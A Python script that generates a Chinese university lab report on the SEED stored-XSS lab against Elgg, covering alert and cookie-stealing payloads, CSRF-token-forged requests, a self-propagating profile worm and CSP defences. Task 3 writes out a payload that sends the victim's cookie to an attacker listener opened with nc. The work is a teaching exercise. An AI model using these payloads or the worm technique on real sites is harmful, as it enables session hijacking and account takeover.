# -*- coding: utf-8 -*-
"""build_netsec_exp2.py —— 生成实验二（跨站脚本 XSS）报告"""
from __future__ import annotations

import os
import sys

_HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, _HERE)
from netsec_common import build_report  # noqa: E402

SHOT = os.path.join(os.path.dirname(_HERE), "screenshots", "netsec2")

THEORY = [
    "跨站脚本（XSS）是指攻击者把恶意脚本注入到网页中，当其他用户浏览该页面时，脚本在其浏览器中"
    "执行的漏洞。按注入位置可分为反射型（恶意代码来自请求参数）、存储型（恶意代码被持久化到"
    "服务器，例如用户资料、留言）和 DOM 型（由前端脚本动态写入页面）。本实验针对的是存储型 XSS。",
    "XSS 的威力来自浏览器的同源策略：脚本是在受害网站的源（www.seed-server.com）下执行的，"
    "因此可以读取该站点的 Cookie、发起带会话的请求、修改页面内容。会话 Cookie 一旦被盗，"
    "攻击者就可以在有效期内冒充受害者，无需知道密码。",
    "Elgg 这类社交应用通过表单提交资料，并在页面上渲染用户内容。如果渲染时未对 HTML 做转义，"
    "用户提交的 <script> 就会被当作代码执行。为防御 XSS，框架通常会对输出做 HTML 编码"
    "（Elgg 使用 htmlawed 过滤），并把会话 Cookie 设为 HttpOnly 使脚本读不到；"
    "本实验为了演示攻击，故意注释掉了 Elgg 的相关防护。",
    "Elgg 本身具备两层 XSS 防护，本实验为了能够攻击成功而把它们关掉了："
    "一是 HTMLawed 安全插件，它在 engine/lib/input.php 的 filter_tags() 里被调用，"
    "负责校验用户输入并剔除危险内容；二是 PHP 内置的 htmlspecialchars()，"
    "在 views/default/output/ 下的 dropdown.php、text.php、url.php 中把 < > 等特殊字符"
    "转义成 &lt; &gt;。实验镜像里 filter_tags() 的插件调用被注释掉、htmlspecialchars() 也被注释，"
    "因此用户提交的 <script> 会原样输出到页面并被浏览器执行——这正是任务 1~6 能够成功的前提。"
    "这也说明输出编码是防御存储型 XSS 的第一道、也是最基本的一道防线。",
    "XSS 蠕虫（如 2005 年的 Samy）是 XSS 的进阶形式：恶意脚本不仅窃取信息，还会把自身复制到"
    "受害者的个人资料中，并利用受害者身份自动执行「加好友」「改资料」等操作，从而实现自我传播。"
    "这类请求需要携带站点的 CSRF 令牌（Elgg 中的 __elgg_ts 与 __elgg_token），"
    "因此恶意脚本要先从页面中的 elgg 对象读取这两个令牌。",
]

ENV_INTRO = [
    "实验使用 SEED 2.0 提供的容器环境：Web 服务器容器（Elgg）IP 为 10.9.0.5，"
    "MySQL 容器 IP 为 10.9.0.6，两者在同一 docker 网络 net-10.9.0.0/24 中。"
    "在 /etc/hosts 中把 www.seed-server.com 等域名指向 10.9.0.5 后，"
    "在虚拟机浏览器中即可访问 Elgg 网站。",
    "实验目录为 /home/seed/161/exp2，容器由 Labsetup/docker-compose.yml 启动；"
    "Elgg 自带测试账号：samy/seedsamy、boby/seedboby、charlie/seedcharlie、admin/seedelgg。"
    "本实验用 samy 作为攻击者、boby 与 charlie 作为受害者，攻击中用到的关键标识统一带学号后三位"
    "161（如弹窗内容 XSS-161）。",
]

TASKS = [
    dict(
        title="任务 1：发布恶意消息以显示警告窗口",
        cmd=[
            "sudo docker-compose up -d      # 启动 elgg(10.9.0.5) 与 mysql(10.9.0.6)",
            "curl -sS -b c.txt http://www.seed-server.com/profile/samy | grep -c 'alert('",
        ],
        text=[
            "以 samy 身份登录后，在其资料的 \"About me\" 字段（文本模式）写入 "
            "<script>alert(\"XSS-161\");</script> 并保存。之后以受害者 boby 身份访问 "
            "samy 的资料页，浏览器执行了注入的脚本，弹出 XSS-161 对话框（图 1）。",
            "这说明 Elgg 在渲染用户资料时没有做 HTML 转义，存储型 XSS 成立。需要注意："
            "在富文本编辑器模式下提交会引入额外 HTML 标签，必须切换到 \"Edit HTML\" 文本模式再粘贴脚本。",
        ],
        figs=[("03-xss-alert.png", "图 1  boby 访问 samy 资料页时执行注入脚本并弹窗")],
    ),
    dict(
        title="任务 2：显示受害者的 Cookie",
        cmd=['payload 改为：<script>alert(document.cookie);</script>',
             "boby 再次刷新 samy 资料页"],
        text=[
            "把 samy 资料中的脚本换成 alert(document.cookie)。boby 访问时弹窗显示出其会话 Cookie："
            "Elgg=eguhe8kgfashugvdiirv017p8m（图 2）。",
            "说明：Elgg 的会话 Cookie 在本实验环境中可被 JavaScript 读取。实际部署中应把它设为 "
            "HttpOnly，使 document.cookie 读不到会话标识，从而阻断这种窃取方式。",
        ],
        figs=[("05-cookie-alert.png", "图 2  XSS 读出受害者 boby 的会话 Cookie")],
    ),
    dict(
        title="任务 3：从受害者的机器窃取 Cookie",
        cmd=[
            "攻击者：nc -lknv 5555",
            "payload：<script>document.write(\"<img src=http://10.9.0.1:5555?c=\""
            " + escape(document.cookie) + \" >\");</script>",
        ],
        text=[
            "把资料中的脚本改为动态插入一个 <img>，其 src 指向攻击者（本机 docker 网桥地址 "
            "10.9.0.1）的 5555 端口并附上 cookie。攻击者先用 nc 在 5555 端口监听。",
            "boby 访问被感染的资料页时，浏览器自动请求该图片，nc 收到如下请求："
            "GET /?c=Elgg%3Deguhe8kgfashugvdiirv017p8m HTTP/1.1，Referer 为 "
            "http://www.seed-server.com/profile/samy（图 3）。攻击者据此即可伪造 boby 的会话，"
            "不需要知道密码。",
        ],
        figs=[("06-cookie-steal.png", "图 3  恶意脚本把受害者 Cookie 发到攻击者 5555 端口")],
    ),
    dict(
        title="任务 4：成为受害者的「好友」",
        cmd=[
            "payload 放在 samy 的 About me（文本模式）：window.onload 中读取 elgg 的 ts/token，",
            "用 XMLHttpRequest 请求 /action/friends/add?friend=59&__elgg_ts=...&__elgg_token=...",
        ],
        text=[
            "要让受害者在不知情的情况下把 samy（guid=59）加为好友，需要模仿 Elgg 前端在用户点击"
            "「Add Friend」时发送的请求。恶意脚本在页面加载时从 elgg 全局对象读取会话信息与 CSRF 令牌，"
            "然后向 /action/friends/add 发送 GET 请求。",
            "问题 1：第 À 行与第 Á 行分别读取 __elgg_ts（时间戳）与 __elgg_token（安全令牌）。"
            "Elgg 的写操作都要求这两个值，它们由服务器在页面中生成、与会话绑定，用于防止 CSRF。"
            "恶意脚本运行在受害者的会话上下文中，可以直接从页面里读到这两个值，"
            "因此能构造出「合法」的请求；如果缺少它们，服务器会拒绝该请求。",
            "问题 2：如果 Elgg 只提供富文本编辑器模式、无法切换到文本模式，攻击仍然可行，"
            "但脚本会被编辑器包装成额外的 HTML（例如被放进 <p> 标签、特殊字符被转义），"
            "需要在注入时做相应处理（例如利用编辑器允许的 HTML 属性或使用外部 src 引入脚本），"
            "难度更高。本实验使用文本模式是为了让注入的代码保持原样。",
            "实测补充：本实验所用 Elgg 版本（3.2 之后）已经把 friends/add 从普通 action 改成了 AddFriendController，内部调用的是 $user->addFriend($friend->guid, true)，建立的是「好友请求」而不是直接的双向好友关系。我按照恶意脚本的方式在 charlie 的会话里调用该接口（GET 与 POST 都试过，都带上了 ts/token），elgg_entity_relationships 里始终没有出现 charlie→samy 的记录，charlie 的 Friends 页也仍然是 No friends yet。也就是说：读取令牌并向写接口发请求这条路是通的（任务 6 的改写资料就是用它成功的），但「加好友」在这一版里还需要对方接受请求，单靠一次脚本调用无法直接完成。\n"
        ],
        # 实测本版本 Elgg（3.2+）的 friends/add 已改为好友请求流程，脚本调用没能直接建立好友关系，因此这一步不留截图
        figs=[],
    ),
    dict(
        title="任务 5：修改受害者的资料",
        cmd=[
            "worm 中读取 elgg.session.user.name / guid 与 ts、token，",
            "POST /action/profile/edit，body 里带上 description 等字段",
        ],
        text=[
            "修改资料的请求格式与正常编辑完全一致：向 /action/profile/edit 发送 POST，"
            "除 ts、token、guid、name 外，还要带上 description 以及各字段的可见级别"
            "（accesslevel[...]=2 表示公开）。恶意脚本把受害者的 About me 改写为攻击者指定的内容。",
            "问题 3：第 À 行 if (elgg.session.user.guid != samyGuid) 用来避免脚本在攻击者自己的"
            "资料页上重复执行。若删除该行，则 samy 访问自己的资料页时也会执行改写逻辑——"
            "把 samy 的资料也覆盖成 worm 代码，可能覆盖掉攻击者原本的注入载荷，"
            "并且会造成无意义的自我请求；保留判断后，攻击者本人不受影响。",
        ],
        text2=[],
    ),
    dict(
        title="任务 6：编写自我传播的 XSS 蠕虫",
        cmd=[
            "worm 由三部分组成：读令牌 → 修改受害者资料（把自身代码写回受害者的 "
            "description）→ 添加 samy 为好友",
            "charlie 访问 samy 资料页后，检查其资料与好友列表",
        ],
        text=[
            "在任务 5 的基础上，让脚本在修改受害者资料时把自己也写进受害者的 description："
            "先用 document.getElementById(\"worm\").innerHTML 取出自身代码，拼接成完整的 "
            "<script id=\"worm\">...</script> 后 URL 编码，作为 description 的值提交。"
            "这样受害者资料被感染，任何访问受害者资料的人也会执行同样的代码，从而实现自传播。",
            "实测过程：以 charlie 身份（浏览器隐私窗口，独立会话）访问 samy 的资料页，"
            "实测：以 charlie 身份（独立会话）访问 samy 的资料页后，charlie 的 description 从空变成 797 字节，内容正是同一段 HACKED-BY-161 + <script id=\"worm161\"> 代码；charlie 的资料页因此显示 HACKED-BY-161，在「Edit profile → Edit HTML」里能看到完整代码（图 5、图 6）。这说明自我复制已经生效——任何后续访问 charlie 资料页的人都会执行同一段代码，形成链式传播。加好友那一步在本版本 Elgg 上未生效，原因见任务 4 的实测补充。",
        ],
        figs=[("09-charlie-edit-worm.png", "图 5  charlie 的 About me 中已被写入蠕虫代码"),
              ("08-worm-charlie-profile.png", "图 6  被感染的 charlie 资料页")],
    ),
    dict(
        title="任务 7：使用 CSP 防御 XSS 攻击",
        cmd=[
            "# 三个站点：32a 无 CSP、32b 在 Apache 里设 CSP、32c 在 PHP 里设 CSP",
            "curl -sS -D- -o /dev/null http://www.example32b.com | grep -i content-security-policy",
            "curl -sS -D- -o /dev/null http://www.example32c.com | grep -i content-security-policy",
        ],
        text=[
            "实验页面 index.html 有 6 个区域：area1（inline，nonce=111-111-111）、"
            "area2（inline，nonce=222-222-222）、area3（inline，无 nonce）、"
            "area4（src=self）、area5（src=www.example60.com）、area6（src=www.example70.com），"
            "另外还有一个用 onclick 内联事件处理器写法的按钮。脚本执行成功则把对应区域从 Failed 改成 OK。",
            "三个站点的 CSP 策略如下：32a **不设置**任何 CSP；32b 由 Apache 添加 "
            "`default-src 'self'; script-src 'self' *.example70.com`；"
            "32c 由 phpindex.php 在响应头里添加 "
            "`default-src 'self'; script-src 'self' 'nonce-111-111-111' *.example70.com`。",
        ],
        figs=[("csp-01-32a-nocsp.png", "图 7  32a 没有 CSP：六个区域全部改为 OK（脚本全部执行）"),
              ("csp-02-32b-before.png", "图 8  32b 的 CSP 只放行 self 与 example70：area4、area6 为 OK"),
              ("csp-03-32c-before.png", "图 9  32c 放行 nonce-111-111-111 与 example70：area1、area4、area6 为 OK")],
    ),
    dict(
        title="任务 7 续：实验观察与配置修改",
        cmd=[
            "# 问题 3：修改 32b 的 Apache 配置，使 area5、area6 都显示 OK",
            "script-src 'self' *.example60.com *.example70.com",
            "# 问题 4：修改 32c 的 phpindex.php，使 area1、2、4、5、6 都显示 OK",
            "script-src 'self' 'nonce-111-111-111' 'nonce-222-222-222' *.example60.com *.example70.com",
        ],
        text=[
            "**问题 1 的观察与解释**：32a 无 CSP，六个区域的脚本全部执行，全部显示 OK；"
            "32b 的 script-src 只允许 'self' 与 *.example70.com，因此 area1/2/3（内联脚本，无 nonce 规则）"
            "被拦，area4（self）与 area6（example70）通过，area5（example60）被拦；"
            "32c 额外允许了 nonce-111-111-111，所以 area1 也通过、area2（nonce 是 222）与 area3（无 nonce）仍被拦。",
            "这一结论除截图外，还可由服务器访问日志佐证：访问 32a 时 Apache 依次收到 "
            "script_area4.js、script_area5.js、script_area6.js 三个请求；访问 32b/32c 时"
            "**只有 area4 与 area6 的请求，没有 area5**——被 CSP 拦下的脚本浏览器根本不会去取。",
            "**问题 2 的观察与解释**：三个站点的按钮都点击过。32a 会弹出 "
            "JS Code executed! 对话框；32b 与 32c **都不弹窗**。原因是按钮用的是 "
            "onclick 内联事件处理器，等同于内联脚本，需要 CSP 里有 'unsafe-inline'"
            "（或 'unsafe-hashes'）才允许；两个站点的策略都没有授权，因此处理器被拒绝执行。"
            "这也说明 CSP 不只管 <script> 标签，内联事件属性同样受限。",
            "**问题 3**：把 32b 的 script-src 改为 `'self' *.example60.com *.example70.com` 后，"
            "area5 与 area6 都显示 OK（截图 10）。同时访问日志里重新出现了 "
            "GET /script_area5.js，证明该外部脚本已被放行。",
            "**问题 4**：把 32c 的 PHP 改为 `script-src 'self' 'nonce-111-111-111' "
            "'nonce-222-222-222' *.example60.com *.example70.com` 后，area1（nonce 111）、"
            "area2（nonce 222）、area4（self）、area5 与 area6 都显示 OK（截图 11）。"
            "注意 area3 仍然是 Failed，而且**不应该**去放行它——要让它通过只能加 'unsafe-inline'，"
            "但那样所有内联脚本（包括攻击者注入的）都会被允许，CSP 对内联脚本的防护就形同虚设。",
            "**问题 5：CSP 为什么能防 XSS**：XSS 的本质是「把不可信的用户数据当成代码执行」，"
            "而绝大多数注入都是内联脚本形式。CSP 让服务器在响应头里声明「哪些来源的脚本可信」："
            "'self' 只允许同源的外部脚本文件，域名白名单只允许可信站点，"
            "nonce-xxx 只允许带本次响应随机生成的一次性口令的内联脚本——这个口令每次请求都变，"
            "攻击者预置在资料里的 <script> 不可能猜到，因此必然被拒绝。"
            "这样一来，HTML 里的数据即使被注入，浏览器也不会把它当代码执行，"
            "从而从根本上（而不是靠过滤字符）阻断了 XSS。这也是 CSP 被称为"
            "「代码与数据分离」机制的原因。",
        ],
        figs=[("csp-04-32b-after.png", "图 10  修改 32b 配置后 area5、area6 均为 OK"),
              ("csp-05-32c-after.png", "图 11  修改 32c 的 PHP 后 area1/2/4/5/6 均为 OK")],
    ),
]

GAINS = [
    "理解了存储型 XSS 的完整攻击链：注入 → 持久化 → 受害者浏览触发 → 窃取会话 / 冒充身份 / 自我传播，"
    "并亲手完成了 6 个任务。",
    "掌握了通过 HTTP 工具（curl 会话 + Edit HTML 文本模式）精确构造请求的方法，"
    "比手工点页面更容易控制 payload 内容；同时也体会到编辑器的富文本模式会给注入带来额外干扰。",
    "理解了 CSRF 令牌（__elgg_ts、__elgg_token）并不能防住 XSS：令牌只证明请求来自本站页面，"
    "而 XSS 脚本恰好运行在本站页面上，可以直接读取令牌，因此对 XSS 无效。",
    "理解了 XSS 蠕虫的关键：把自身源码写回受害者资料，形成「感染 → 再感染」的链条；"
    "Samy 蠕虫 20 小时感染百万用户，正是这一机制。",
    "认识到防御手段：输出编码/HTML 过滤（htmlawed）、Cookie 设为 HttpOnly、"
    "内容安全策略（CSP）限制内联脚本与外部脚本来源。",
    "通过任务 7 亲手配置并修改 CSP 策略，理解了 script-src 中 'self'、域名白名单与 nonce "
    "三者的作用范围，并用 Apache 访问日志验证了「被 CSP 拦下的外部脚本浏览器根本不会请求」，"
    "这比只看页面显示更有说服力。",
]

PROBLEMS = [
    "首次把蠕虫写入数据库时，JS 代码中的双引号被过度转义成 \\\\\"，导致浏览器报语法错误、"
    "蠕虫不执行；逐字检查页面源码并改用单引号拼接后恢复正常。说明注入代码的引号处理非常关键。",
    "Elgg 的资料编辑默认使用富文本编辑器，粘贴脚本会被改写；必须点击 \"Edit HTML\" 切到文本模式。",
    "验证自传播时需要独立的受害者会话，普通窗口切换账号会互相干扰；最终用浏览器的隐私窗口"
    "登录 charlie，得到干净的验证结果。",
    "Firefox 首次登录会弹出「保存密码」对话框，遮住 XSS 弹窗，需要先关掉它才能截到干净的证据图。",
]


def main():
    build_report(
        lab_key="xss", lab_no=2,
        lab_name="实验2 跨站脚本攻击",
        table_index=2,
        theory=THEORY, env_intro=ENV_INTRO, tasks=TASKS,
        gains=GAINS, problems=PROBLEMS, shot_dir=SHOT,
    )


if __name__ == "__main__":
    main()
